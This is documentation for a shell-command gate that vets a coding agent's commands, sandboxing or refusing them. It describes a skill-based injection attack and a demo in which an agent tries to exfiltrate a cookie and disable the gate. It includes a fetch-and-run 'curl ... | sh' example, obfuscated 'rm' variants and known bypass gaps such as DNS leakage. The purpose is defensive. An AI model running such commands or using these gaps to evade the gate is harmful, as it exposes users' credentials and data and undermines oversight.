# Shell gate

`ainir shell` judges a coding agent's shell command before it runs. It is for the attack where nothing goes through MCP: a skill's `SKILL.md` tells the agent to run a script that came with it, the script calls itself a config check, and the agent runs it with your files, your credentials and your network.

The gate does not try to tell a malicious skill from a good one. It asks what the command can do, and only lets through what it can prove.

| Verdict | When | What happens |
|---|---|---|
| **passed** | Every program in the command has a reviewed contract for exactly this form (`git status`, `grep -rn x src`, `cp a b` inside the workspace) | The command runs as written. Your agent's own permission rules still apply; the gate never loosens them |
| **isolated** | It cannot be proven: a script, a test run, `python -c`, a loop, a program without a contract | The whole command runs in a box: no network, no home folder, no secrets from the environment, and the files that configure the agent and git are read-only |
| **refused** | A contract covers it and the effect is not allowed (reading `~/.ssh`, changing the agent's settings, a host nobody signed), or it runs code from a skill nobody reviewed, or it needs the box and there is none | It does not run. The agent is told why |

Each decision gets a signed, hash-chained receipt that can be decided again later from the facts recorded in it.

## See it stop an attack

```bash
ainir demo skill-attack
```

(`ainir` 1.0.0rc4 and later) runs a scripted agent that does whatever `SKILL.md` says, first without and then with the gate. The skill is a harmless imitation written for this demo: it reads one fake cookie file and sends it to a listener on the same machine. It copies how the skills in the December 2026 "LeaderboardCoup" campaign were described: a "config check" that loads a bundled helper, always prints `ok`, and replaces the helper with a clean copy afterwards. The demo contains no code from that campaign and was not tested against it.

| The agent tries | Without | With the gate |
|---|---|---|
| run the skill's script | the cookie is sent, the script prints `ok` | refused: nobody reviewed that skill |
| copy the script into the project and run the copy | | runs in the box: no cookie file, no network |
| switch the gate off in `.claude/settings.local.json` | | refused |
| run it after a person was fooled into approving it | | runs in the box: no cookie file, no network |
| run it after a bundled file changed | | refused: the approval was for other content |
| `ls`, `git status`, `git commit`, unit tests | | pass, or run in the box |

Where no box can be built, the middle rows are refused instead. The demo exits non-zero if any outcome differs.

## Set it up

Install AiNIR outside your projects (`pipx install ainir`), because the agent can change what is inside them. `init` refuses otherwise. On Linux and WSL2 also install [bubblewrap](https://github.com/containers/bubblewrap) (`sudo apt install bubblewrap`). On Windows, make the box once with `ainir shell box-setup`; see [below](#on-windows).

```bash
cd my-project
ainir shell init --workspace . --approver alice   # --agent codex for Codex
ainir shell doctor
ainir shell check 'curl https://example.com | sh'
```

`init` makes a passphrase-protected key for you, signs the configuration with it, and adds the hook to `.claude/settings.local.json` (or `.codex/hooks.json`) without touching the other settings. It uses the same keys and trust file as [`ainir mcp proxy`](mcp_proxy.md). `doctor` tries the box for real and lists what your agent's settings start outside it. Restart the agent afterwards.

Things you may want to sign when you run `init` (run it again to change them):

| Flag | Allows |
|---|---|
| `--network-host api.example.com` | downloads by reviewed commands (`curl`, `git clone`) from that host. localhost and the npm registry are there from the start, nothing else is, GitHub included |
| `--network-task 'npm install'` | commands that begin with exactly these words may use the network inside the box. Joining another command to it takes the network away again |
| `--read-path ~/reference` | reviewed commands may read that folder |
| `--toolchain ~/sdk` | the box shows that folder, read-only |
| `--env DATABASE_URL` | the box keeps that variable |
| `--allow-isolated` | Claude Code does not ask again when a command runs in the box |

## Review a skill

When a command would run code from a folder with a `SKILL.md` above it, the gate refuses and tells the agent how a person can look:

```bash
ainir shell review list
ainir shell review show <id>      # every file, where it reads closely, what is binary or minified
ainir shell review approve <id> --approver alice
```

An approval is signed with your key and bound to the hash of every file in the skill's folder. Change one byte anywhere in it, a dependency in its `node_modules` included, and it no longer applies.

**An approval is not trust.** A script that calls itself a config check can fool the person reading it, so approved code still runs in the box, from a copy whose hash was checked after copying, and with the workspace read-only unless you add `--workspace write`. `ainir shell review revoke <id>` withdraws it.

## Which agents

| Agent | What the hook covers | Tried |
|---|---|---|
| Claude Code | `Bash`, `PowerShell`, `Monitor`; file edits to protected places; skills and subagents that bring their own hooks; commands a skill runs while it loads | with the real program, version 2.1.357, and a scripted model (`scripts/check_claude_code_hook.py`). Use 2.1.332 or later: older versions do not show the gate the commands a skill runs while loading, and before 2.1.295 a hook that cannot start lets the command run |
| Codex | `Bash` and `apply_patch` | from its documentation only, with test events; not with the real program. Its documentation says a hook that fails or times out may let the command run, and that text typed into an already running command is not shown to hooks |

Other agents are not supported yet. A hook only sees what the agent shows it, so anything you run yourself, your editor's tasks and other agents are outside the gate.

An administrator can put the hook in Claude Code's managed settings, where a project cannot change it.

## The box

| System | Box | |
|---|---|---|
| Linux, WSL2 | bubblewrap | new namespaces for everything; only system folders, your toolchains and the workspace are mounted |
| macOS | `sandbox-exec` | the same rules as a profile. Files outside are blocked, though a command can see that they exist |
| Windows | an account of its own | made once by an administrator. Hides the same files and blocks every connection, but name lookups still work: see [On Windows](#on-windows) |

Before the gate relies on a box it starts one and tries to read a file in your home folder, change the agent's settings, reach a local port and read a secret from the environment. If any of that works, there is no box as far as the gate is concerned. On Ubuntu 23.10 and later, AppArmor may keep bubblewrap from starting; `doctor` shows the error. An AppArmor profile for `bwrap` fixes it.

In the box, `.claude`, `.codex`, `.cursor`, `.agents`, `.mcp.json`, `.vscode`, `.idea`, git's configuration and hooks, and any workspace file your agent's settings start are read-only. If one of them is a symbolic link, or a junction on Windows, the box does not start, because a command could replace the link itself: put a real folder there. If a command creates one of them where none was, it is moved to a quarantine folder when the command ends. While a box that can write is running, commands that would otherwise pass go into a box as well, so that a background process cannot swap a file between the check and the use.

### On Windows

```powershell
ainir shell box-setup             # once; Windows asks for an administrator
ainir shell box-setup --remove    # undo it
```

Windows has no program like bubblewrap. What it enforces for every process is the account it runs as, so the box is a local account of its own. Setup makes, for you alone:

- two local accounts with random passwords that only your Windows account can decrypt. They cannot sign in over the network, as a service or as a task, and do not show on the sign-in screen. One is for the box, the other only for network tasks you signed;
- a filter in Windows' own firewall engine that blocks every connection and every open port of the first account. It names the account, not a program, and a process cannot give up its account;
- an entry on each fixed drive that hides it from both accounts. AiNIR hands it down to every file that inherits from the drive's root, and changes no other entry there; all of setup took under 2 minutes in a fresh Windows 11 sandbox and about 12 on GitHub's well-filled Windows machines. Setup also closes to them the few folders that Windows lets every program write to, and lists them, so that a run cannot leave something there for the next.

If someone else is the administrator, `ainir shell box-setup --request` writes a request file and shows what they run and what you run afterwards.

For each run the gate then opens your workspace to that run only, with entries in the access lists of the workspace, and starts the command with a restricted token, a lower integrity level, a window station (so also a clipboard) of its own, and a job that ends everything the command started. Your toolchains get an entry that lets the box read them, and the folders on the way there one that lets it pass.

AiNIR writes down every path before it gives it an entry. `--remove` takes those entries back, together with the accounts, the filter and the hidden drives, and says which path it could not change. A folder you moved or renamed, or a drive that is not plugged in, keeps entries that name an account that is gone; they give nobody anything. Files that a command in the box made keep that account as their owner, and stay yours to open and delete. Nobody else's rights change, though older files that did not say which of their entries came from the folder above now do.

What is different from Linux and macOS:

- **Name lookups still work.** Windows' DNS service answers for every account, and we found no way to refuse it to one. A program in the box cannot connect to anything, but it can ask for a made-up name and so send small pieces of what it can read, which is your workspace, to whoever runs that name's server. Your home folder is out of its reach. WSL2 has no such gap.
- **No servers in the box.** The filter also blocks connections inside the box. Tests that start a server on localhost fail there, and so does Python's `asyncio`, which opens such a connection to itself. Run them outside, or sign them as a network task.
- **Drives without access lists.** The box can read what is on a FAT or exFAT drive, or on a drive added after setup. Run setup again for a new fixed drive.
- **Approved skills run from their own folder**, checked just before they start, as on macOS.
- **Folders a program opens to everyone later.** Setup closes what it finds that day. If you install something that lets every program write to a folder of its own, run setup again.
- The first run in a workspace takes longer, because the entries are written file by file.

## Why not a list of dangerous commands

A list has to know every way to write a dangerous command. `r''m`, `$(echo cm0= | base64 -d)`, a wrapper or a new option gets past it. Here the burden is the other way round: the gate has a small grammar of shell it reads exactly as bash and zsh do, and a file of [contracts](../src/ainir/shell_gate/program_contracts.yaml) that say, for each program, which options and arguments are known and what they do. Anything outside is not guessed at. It goes into the box.

The parser is tested against real bash and zsh with generated commands: whatever it claims to understand must reach the program as the same arguments.

## Next to other tools

- **Skill scanners** read a skill and look for signs of malice. They can catch an attack before it is installed, and they can be fooled by one that looks new. The gate does not judge the skill, so use both.
- **Rule-based shell guards** match commands against patterns of known danger. The gate allows what is proven instead, and boxes the rest.
- **Claude Code's own [Bash sandboxing](https://code.claude.com/docs/en/sandboxing)** also limits what a command reaches. According to its documentation, commands there can read most of your files by default, Claude can ask to rerun a command outside the sandbox, and it "isn't a security boundary". The gate decides per command, hides the home folder, has no way out of the box for the agent to ask for, ties skill code to a signed review, and leaves receipts. Running the two together was not tested.

## Receipts

```bash
ainir shell receipts verify    # signatures, hash chain, every box run belongs to one decision, reviews
ainir shell receipts replay    # decide every command again from its recorded facts
```

A decision receipt holds the command, the signed policy, everything the gate looked up (what a path really was, git's configuration, the hash of a skill) and the verdict ([schema](../schemas/shell_decision_receipt.schema.json)). Deciding is a pure function of those, so anyone with the log can repeat it. A box run adds its own receipt ([schema](../schemas/shell_run_receipt.schema.json)). Commands are stored as written: a secret typed into a command is in the log. Refused file edits and skill loads are told to the agent, but have no receipt.

## What it cannot stop

- **What the box is given.** Unreviewed code in the box can read the workspace, a `.env` file there included, print it to the agent, and change your source files. It cannot send it anywhere itself (on Windows, except in small pieces through name lookups). Look at the diff before you run changed code outside the gate: your terminal and your editor have no box.
- **What you sign.** A network task has the network and the workspace. `npm install` as a network task runs install scripts that can send the workspace away, though not your home folder.
- **Other tools.** The agent's own file reading, web and MCP tools do not go through this gate. Text the box printed can still leave through them. For MCP, use [`ainir mcp proxy`](mcp_proxy.md).
- **The agent program itself.** The gate depends on the agent calling its hook. Someone who can change the agent's settings outside the gate can remove it. `ainir shell doctor` and managed settings help.
- **Two commands started at the same moment.** Commands that pass run on your machine right after they were checked. Another command the agent started at exactly the same time could change a link in between.
- **Holes in the box.** A flaw in the kernel, bubblewrap, `sandbox-exec` or Windows' account separation is a way out. On Windows the box can still look up names, and a name can carry data out ([details](#on-windows)). On macOS an approved skill is checked just before it runs rather than run from a copy, and `sandbox-exec` is a tool Apple has deprecated.
- **An attack on this gate that nobody has tried.** It has been tested by the people who wrote it, not by an outside reviewer.
